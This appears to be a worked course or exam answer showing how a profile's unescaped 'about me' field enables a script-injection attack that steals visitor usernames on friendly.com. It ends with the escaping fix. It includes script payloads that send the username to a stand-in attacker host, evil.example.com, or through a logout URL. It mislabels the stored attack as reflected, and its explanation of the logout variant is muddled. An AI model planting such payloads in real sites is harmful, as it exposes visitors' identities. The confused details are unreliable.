# Question A: Privacy Violation — Stealing Visitor Usernames via Reflected XSS

## Attack Overview

Eve can exploit **Cross-Site Scripting (XSS)** to discover the usernames of users who visit her profile. Because her *"about me"* section is rendered as raw HTML, she can inject a malicious `<script>` element whose JavaScript executes in the context of **the logged-in visitor's session**.

## Step-by-step Attack

### Step 1 — Script injection in the "about me" field

Eve enters the following HTML into her *"about me"* section:

```html
<script>
  // 1. Locate the element that displays the current visitor's username.
  //    (Its class or id is determined by observing the profile page DOM.)
  const username = document.querySelector('.current-username').textContent.trim();

  // 2. Exfiltrate the username to a server under Eve's control.
  new Image().src =
    'https://evil.example.com/steal?u=' + encodeURIComponent(username);
</script>
```

**Why this works:** The script runs in the **same origin** (friendly.com) and **same session** as the visiting user. Therefore it has full access to the page DOM, including any element that renders that user's username in the top-right corner.

### Step 2 — Username retrieval by Eve

Eve hosts a server at `evil.example.com` that logs the `u` query parameter from incoming requests. When any user visits Eve's profile, the injected script fires and sends a GET request to:

```
https://evil.example.com/steal?u=alice123
```

Eve reads the request logs and instantly learns that the visitor's username is `alice123`.

### Alternative: abuse the logout endpoint (no external server needed)

If Eve does **not** control an external server, she can still exfiltrate the username by sending it to the logout endpoint, which every visitor will use:

```html
<script>
  const username = document.querySelector('.current-username').textContent.trim();
  new Image().src = 'https://friendly.com/logout?target=' + encodeURIComponent(username);
</script>
```

In this variant the stolen username is smuggled as a query parameter into the logout request that the victim is likely to make. Eve can then inspect the server-side access logs of friendly.com (if she is a site administrator) or, more practically, use the external-server variant above.

## Why the privacy guarantee is broken

The site's stated property — *"a user cannot know who visited his profile"* — relied on the assumption that profile pages only render **static, text-only content**. By allowing arbitrary HTML (and thus arbitrary script execution), the site violates the **same-origin policy's trust boundary**: every visitor to Eve's profile unintentionally triggers client-side code that runs with that visitor's identity, credentials, and DOM context. This turns the profile page into a phishing vector and completely undermines the visitor-privacy guarantee.

## Security conclusion

The root cause is the lack of **output encoding / HTML escaping** on the "about me" field when it is rendered to other users. The fix is to treat the "about me" field as **untrusted user input** and apply strict HTML escaping (e.g., `&lt;` for `<`, `&gt;` for `>`) or, better yet, restrict it to a safe subset such as plain text or a limited Markdown subset that never produces `<script>` elements.
